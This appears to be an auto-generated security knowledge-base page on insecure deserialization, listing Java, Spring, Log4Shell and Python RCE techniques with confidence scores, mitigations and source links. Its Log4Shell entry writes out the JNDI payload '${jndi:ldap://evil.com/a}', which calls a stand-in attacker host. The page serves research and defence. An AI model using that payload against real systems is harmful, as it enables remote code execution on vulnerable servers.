<!-- GENERATED from db/wks.db — do not edit -->
# Insecure Deserialization

> surface: `web` · CWE: CWE-502 · OWASP: A08:2021
> maturity: **researching** — 5 items, 5 supported, 0 FP rules, 0 chains

Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.

**Aliases:** insecure deserialization, deserialization, pickle deserialization, java deserialization gadget, php object injection

## Technique

- **Java RCE: deserialization gadget chains, JNDI/LDAP, SpEL, Groovy, JSP/Servlet, Log4j, Spring, Hibernate, Jackson, Fastjson**  
  `high_confidence` · score 0.9175 · disproved by: Disable untrusted deserialization, JEP 290 filter, disable JNDI, restrict SpEL/Groovy, Jackson safe config, Fastjson safeMode
  sources: <local://fastjson-autotype> · <local://jackson-default-typing> · <local://java-jndi-rce> · <local://java-ysoserial> · <local://jep290-filter>
- **Spring Framework RCE: Spring4Shell (CVE-2022-22965), SpEL injection, Data Binding RCE, Cloud Function RCE**  
  `high_confidence` · score 0.9175 · disproved by: Upgrade Spring, disable SpEL in user input, restrict Data Binding, secure Actuator, disable unsafe SnakeYAML
  sources: <local://cve-2022-22963> · <local://cve-2022-22965> · <local://snakeyaml-deserialization> · <local://spring-actuator-rce> · <local://spring-spel-injection>
- **Insecure deserialization: untrusted data deserialized without validation leading to RCE (Java, .NET, PHP, Python, Node.js)**  
  `high_confidence` · score 0.89 · disproved by: Avoid deserializing untrusted data, use safe formats (JSON), integrity checks, allowlist classes, disable dangerous gadgets
  sources: <local://cwe-502> · <local://owasp-deserialization> · <local://phpggc-tool> · <local://portswigger-deserialization> · <local://ysoserial-java>
- **Log4Shell (CVE-2021-44228): JNDI injection via log4j2 lookup pattern ${jndi:ldap://evil.com/a} for RCE**  
  `high_confidence` · score 0.89 · disproved by: Upgrade to 2.17.0+, log4j2.formatMsgNoLookups=true, remove JndiLookup class, WAF rules
  sources: <local://cve-2021-44228> · <local://jndi-exploit-kit> · <local://log4j-mitigation> · <local://log4j-scan-tool> · <local://log4j2-jndi>
- **Python RCE: pickle/yaml deserialization, eval/exec, subprocess, template injection, flask/django debug RCE, __reduce__ gadget chains**  
  `high_confidence` · score 0.89 · disproved by: Never deserialize untrusted data, avoid eval/exec, no shell=True, disable debug, sandbox templates, safe_load
  sources: <local://django-debug-rce> · <local://flask-debug-rce> · <local://python-marshal-rce> · <local://python-pickle-rce> · <local://python-yaml-unsafe>

## Known gaps

Not yet satisfied: `items`, `fp_rules`, `chain`, `skill`
